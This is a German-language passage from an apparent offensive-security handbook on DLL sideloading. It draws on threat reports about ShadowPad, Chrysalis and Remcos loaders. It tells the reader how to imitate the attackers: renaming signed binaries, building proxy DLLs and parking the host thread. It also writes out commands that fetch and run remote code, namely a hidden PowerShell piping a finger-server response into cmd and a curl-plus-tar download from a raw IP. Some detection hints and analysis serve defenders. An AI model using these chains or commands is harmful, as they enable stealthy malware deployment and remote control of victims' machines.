Check Point beschrieb, wie Ink Dragon ShadowPad mithilfe einer **Dreiergruppe aus Dateien** bereitstellt, um sich unauffällig in legitime Software einzufügen und zugleich die eigentliche Payload auf dem Datenträger verschlüsselt zu halten:<sup>[[12]](#references)</sup>

1. **Signierte Host-EXE** – ausführbare Dateien von Anbietern wie AMD, Realtek oder NVIDIA werden missbraucht (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Die Angreifer benennen die ausführbare Datei um, damit sie wie eine Windows-Binärdatei aussieht (beispielsweise `conhost.exe`), doch die Authenticode-Signatur bleibt gültig.
2. **Bösartige Loader-DLL** – sie wird neben der EXE unter einem erwarteten Namen abgelegt (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Die DLL ist üblicherweise eine mit dem ScatterBrain-Framework verschleierte MFC-Binärdatei; ihre einzige Aufgabe besteht darin, den verschlüsselten Blob zu finden, ihn zu entschlüsseln und ShadowPad reflektiv in den Speicher zu laden.
3. **Verschlüsselter Payload-Blob** – er wird häufig als `<name>.tmp` im selben Verzeichnis gespeichert. Nachdem der Loader die entschlüsselte Payload in den Speicher geladen hat, löscht er die TMP-Datei, um forensische Beweise zu vernichten.

Hinweise zur Vorgehensweise:

* Durch das Umbenennen der signierten EXE (während der ursprüngliche `OriginalFileName` im PE-Header erhalten bleibt) kann sie sich als Windows-Binärdatei ausgeben und zugleich die Herstellersignatur behalten. Ahmen Sie daher Ink Dragons Vorgehen nach und legen Sie Binärdateien ab, die wie `conhost.exe` aussehen, tatsächlich aber AMD-/NVIDIA-Dienstprogramme sind.
* Da die ausführbare Datei weiterhin als vertrauenswürdig gilt, muss bei den meisten Allowlisting-Kontrollen lediglich Ihre bösartige DLL neben ihr liegen. Konzentrieren Sie sich darauf, die Loader-DLL anzupassen; die signierte Host-Datei kann in der Regel unverändert ausgeführt werden.
* Der Entschlüsseler von ShadowPad erwartet, dass der TMP-Blob neben dem Loader liegt und beschreibbar ist, damit er die Datei nach dem Laden in den Speicher mit Nullen überschreiben kann. Lassen Sie das Verzeichnis beschreibbar, bis die Payload geladen ist; sobald sie sich im Speicher befindet, kann die TMP-Datei zur Wahrung der OPSEC gefahrlos gelöscht werden.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS-Stager + Sideloading-Kette mit schrittweise bereitgestelltem Archiv (finger → tar/curl → WMI)

Die Operatoren kombinieren DLL-Sideloading mit LOLBAS, sodass die bösartige DLL neben der vertrauenswürdigen EXE das einzige eigens erstellte Artefakt auf dem Datenträger ist:<sup>[[1]](#references)</sup>

- **Loader für Remote-Befehle (Finger):** Eine verborgene PowerShell-Instanz startet `cmd.exe /c`, ruft Befehle von einem Finger-Server ab und leitet sie per Pipe an `cmd` weiter:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` ruft Text über TCP/79 ab; `| cmd` führt die Serverantwort aus, sodass Angreifer die zweite Stufe serverseitig austauschen können.

- **Integriertes Herunterladen und Entpacken:** Ein Archiv mit einer unverdächtigen Dateiendung herunterladen, entpacken und das Sideload-Ziel zusammen mit der DLL in einem zufällig benannten Ordner unter `%LocalAppData%` ablegen:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` unterdrückt die Fortschrittsanzeige und folgt Weiterleitungen; `tar -xf` verwendet das in Windows integrierte tar.

- **WMI/CIM-Start:** Starte die EXE über WMI, damit die Telemetrie einen von CIM erstellten Prozess zeigt, während er die DLL aus demselben Verzeichnis lädt:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funktioniert mit Binärdateien, die lokale DLLs bevorzugen (z. B. `intelbq.exe`, `nearby_share.exe`); die Payload (z. B. Remcos) läuft unter dem vertrauenswürdigen Namen.

- **Erkennung:** Alarm auslösen, wenn bei `forfiles` `/p`, `/m` und `/c` gemeinsam auftreten; außerhalb von Administrationsskripten ist das ungewöhnlich.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Fallstudie: NSIS-Dropper + Sideloading über den Bitdefender Submission Wizard (Chrysalis)

Bei einer kürzlich beobachteten Lotus-Blossom-Intrusion wurde eine vertrauenswürdige Update-Kette missbraucht, um einen mit NSIS gepackten Dropper auszuliefern, der DLL-Sideloading und vollständig im Arbeitsspeicher ausgeführte Payloads vorbereitete.<sup>[[13]](#references)</sup>

Ablauf der Angriffstechnik
- `update.exe` (NSIS) erstellt `%AppData%\Bluetooth`, markiert das Verzeichnis als **HIDDEN**, legt einen in `BluetoothService.exe` umbenannten Bitdefender Submission Wizard, eine bösartige `log.dll` und einen verschlüsselten Blob namens `BluetoothService` ab und startet anschließend die EXE.
- Die Host-EXE importiert `log.dll` und ruft `LogInit`/`LogWrite` auf. `LogInit` lädt den Blob per mmap; `LogWrite` entschlüsselt ihn mit einem benutzerdefinierten LCG-basierten Stream (Konstanten **0x19660D** / **0x3C6EF35F**, aus einem vorherigen Hash abgeleitetes Schlüsselmaterial), überschreibt den Puffer mit Shellcode im Klartext, gibt temporäre Speicherbereiche frei und springt zum Shellcode.
- Um eine IAT zu vermeiden, ermittelt der Loader APIs, indem er Exportnamen mit **FNV-1a-Basis 0x811C9DC5 + Primzahl 0x1000193** hasht, anschließend eine Murmur-artige Avalanche-Funktion (**0x85EBCA6B**) anwendet und das Ergebnis mit gesalzenen Ziel-Hashes vergleicht.

Haupt-Shellcode (Chrysalis)
- Entschlüsselt ein PE-ähnliches Hauptmodul durch fünf Durchläufe mit wiederholten Additions-, XOR- und Subtraktionsoperationen mit dem Schlüssel `gQ2JR&9;` und lädt dann dynamisch `Kernel32.dll` → `GetProcAddress`, um die Auflösung der Importe abzuschließen.
- Rekonstruiert DLL-Namenszeichenfolgen zur Laufzeit durch bitweise Rotations- und XOR-Transformationen pro Zeichen und lädt anschließend `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Verwendet einen zweiten Resolver, der die **PEB → InMemoryOrderModuleList** durchläuft, jede Exporttabelle in 4-Byte-Blöcken mit Murmur-artiger Durchmischung verarbeitet und nur dann auf `GetProcAddress` zurückgreift, wenn der Hash nicht gefunden wird.

Eingebettete Konfiguration & C2
- Die Konfiguration befindet sich in der abgelegten Datei `BluetoothService` bei **Offset 0x30808** (Größe **0x980**) und wird mit dem Schlüssel `qwhvb^435h&*7` per RC4 entschlüsselt. Dadurch werden die C2-URL und der User-Agent offengelegt.
- Beacons erstellen ein durch Punkte getrenntes Hostprofil, stellen das Tag `4Q` voran und verschlüsseln es dann mit dem Schlüssel `vAuig34%^325hGV` per RC4, bevor sie es über HTTPS mit `HttpSendRequestA` senden. Antworten werden per RC4 entschlüsselt und anhand eines Tag-Switches verarbeitet (`4T` Shell, `4V` Prozessausführung, `4W/4X` Dateischreibvorgang, `4Y` Lesen/Exfiltration, `4\\` Deinstallation, `4` Laufwerks-/Dateiaufzählung + Fälle für Übertragung in Blöcken).
- Der Ausführungsmodus wird durch CLI-Argumente gesteuert: keine Argumente = Persistenz installieren (Dienst/Run-Schlüssel), die auf `-i` verweist; `-i` startet die eigene Datei mit `-k` erneut; `-k` überspringt die Installation und führt die Payload aus.

Beobachteter alternativer Loader
- Bei derselben Intrusion wurde Tiny C Compiler abgelegt und `svchost.exe -nostdlib -run conf.c` aus `C:\ProgramData\USOShared\` ausgeführt, wobei `libtcc.dll` daneben lag. Der vom Angreifer bereitgestellte C-Quellcode enthielt eingebetteten Shellcode, wurde kompiliert und im Arbeitsspeicher ausgeführt, ohne dass eine PE-Datei auf den Datenträger geschrieben wurde. So lässt sich dies nachstellen:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Diese TCC-basierte Kompilierungs- und Ausführungsphase importierte `Wininet.dll` zur Laufzeit und lud Shellcode für eine zweite Phase von einer fest einprogrammierten URL herunter. So entstand ein flexibler Loader, der sich als Compilerlauf tarnte.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading über einen signierten Host mit Export-Proxying + Parken des Host-Threads

Manche DLL-Sideloading-Ketten ergänzen **Maßnahmen zur Stabilisierung**, damit der legitime Host lange genug aktiv bleibt, um spätere Phasen zuverlässig zu laden, statt nach dem Laden der bösartigen DLL abzustürzen.<sup>[[11]](#references)</sup>

Beobachtetes Muster
- Eine vertrauenswürdige EXE neben einer bösartigen DLL ablegen, die den erwarteten Abhängigkeitsnamen trägt, etwa `version.dll`.
- Die bösartige DLL **leitet jeden erwarteten Export per Proxy** an die echte System-DLL weiter (beispielsweise `%SystemRoot%\\System32\\version.dll`), damit die Importauflösung weiterhin funktioniert und der Host-Prozess betriebsfähig bleibt.
- Nach dem Laden **patcht die bösartige DLL den Einstiegspunkt des Hosts**, sodass der Hauptthread in einer Endlosschleife mit `Sleep` landet, statt zu enden oder Codepfade auszuführen, die den Prozess beenden würden.
- Ein neuer Thread übernimmt die eigentliche bösartige Arbeit: Er entschlüsselt den Namen oder Pfad der DLL für die nächste Phase (RC4/XOR sind verbreitet) und lädt sie anschließend mit `LoadLibrary`.

Warum das wichtig ist
- Normales DLL-Proxying erhält die API-Kompatibilität, garantiert aber nicht, dass der Host für spätere Phasen lange genug aktiv bleibt.
- Den Hauptthread mit `Sleep(INFINITE)` zu parken, ist eine einfache Möglichkeit, den signierten Prozess im Speicher zu halten, während der Loader in einem Worker-Thread entschlüsselt, weitere Phasen vorbereitet oder eine Netzwerkverbindung aufbaut.
- Wer nur nach einer verdächtigen `DllMain` sucht, übersieht dieses Muster, wenn das auffällige Verhalten erst auftritt, nachdem der Einstiegspunkt des Hosts gepatcht wurde und ein zweiter Thread gestartet ist.

Minimaler Ablauf
1. Die signierte Host-EXE kopieren und ermitteln, welche DLL sie aus dem lokalen Verzeichnis lädt.
2. Eine Proxy-DLL erstellen, die dieselben Funktionen exportiert und an die legitime DLL weiterleitet.
3. In `DllMain(DLL_PROCESS_ATTACH)` einen Worker-Thread erstellen.
4. Von diesem Thread aus den Einstiegspunkt des Hosts oder die Startroutine des Hauptthreads so patchen, dass eine Schleife mit `Sleep` ausgeführt wird.
5. Den DLL-Namen beziehungsweise die Konfiguration für die nächste Phase entschlüsseln und `LoadLibrary` aufrufen oder die Payload per Manual Mapping laden.

Ansatzpunkte für die Erkennung
- Signierte Prozesse, die `version.dll` oder ähnlich verbreitete Bibliotheken aus ihrem eigenen Anwendungsverzeichnis statt aus `System32` laden.
- Speicher-Patches am Prozesseinstiegspunkt kurz nach dem Laden des Images, insbesondere Sprünge oder Aufrufe, die zu `Sleep`/`SleepEx` umgeleitet werden.
- Von einer Proxy-DLL erstellte Threads, die unmittelbar `LoadLibrary` für eine zweite DLL mit entschlüsseltem Namen aufrufen.
- Proxy-DLLs für sämtliche Exports, die neben EXE-Dateien von Softwareanbietern in beschreibbaren Staging-Verzeichnissen wie `ProgramData`, `%TEMP%` oder Pfaden entpackter Archive abgelegt werden.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Red Canary – Erkenntnisse aus der Bedrohungsanalyse: Januar 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 – Rechteausweitung mit TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store – TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL-Hijacking](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL-Hijacking in Windows. Einfaches C-Beispiel.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore setzt neue Malware ein, die Europa ins Visier nimmt](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Wenn DLL-Hijacks auf Windows-Hilfsprogramme treffen](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Digitale Doppelgänger: Anatomie sich wandelnder Identitätsvortäuschungskampagnen, die Gh0st RAT verbreiten](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Konvergierende Interessen: Analyse von Bedrohungsclustern, die eine südostasiatische Regierung ins Visier nehmen](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Einblick in Ink Dragon: Das Relay-Netzwerk und die Funktionsweise einer verdeckten offensiven Operation](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Die Chrysalis-Backdoor: Eine eingehende Analyse des Toolkits von Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: ZipSlip → DLL-Hijack-Kette](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Nachverfolgung der Spionagekampagnen von Iranian APT Screening Serpens im Jahr 2026](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – Element `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – Element `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – Element `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – Element `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – Element `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – Element `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Schnell und ungestüm: Operationen von Nimbus Manticore während des Iran-Konflikts](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Aufgabenaktionen](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 nimmt südostasiatische Regierungen und kritische Infrastrukturen ins Visier](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Rekonstruktion und Erkennung von DLL-Suchreihenfolgen-Hijacking unter Windows mit Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Native Bibliotheken mit Native AOT erstellen](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native Exports mit Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Suchreihenfolge für Dynamic-Link-Bibliotheken](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE-Format](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Aufdeckung einer in legitime Software eingebetteten SectopRAT-Variante](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Der Diebstahl von LIGHTSHOW (Teil eins)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operation FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader: XAML-basiertes Framework zum Laden von .NET-Code](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks kapert den Mechanismus zur Markenwerbung der Sogou-Eingabemethode](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
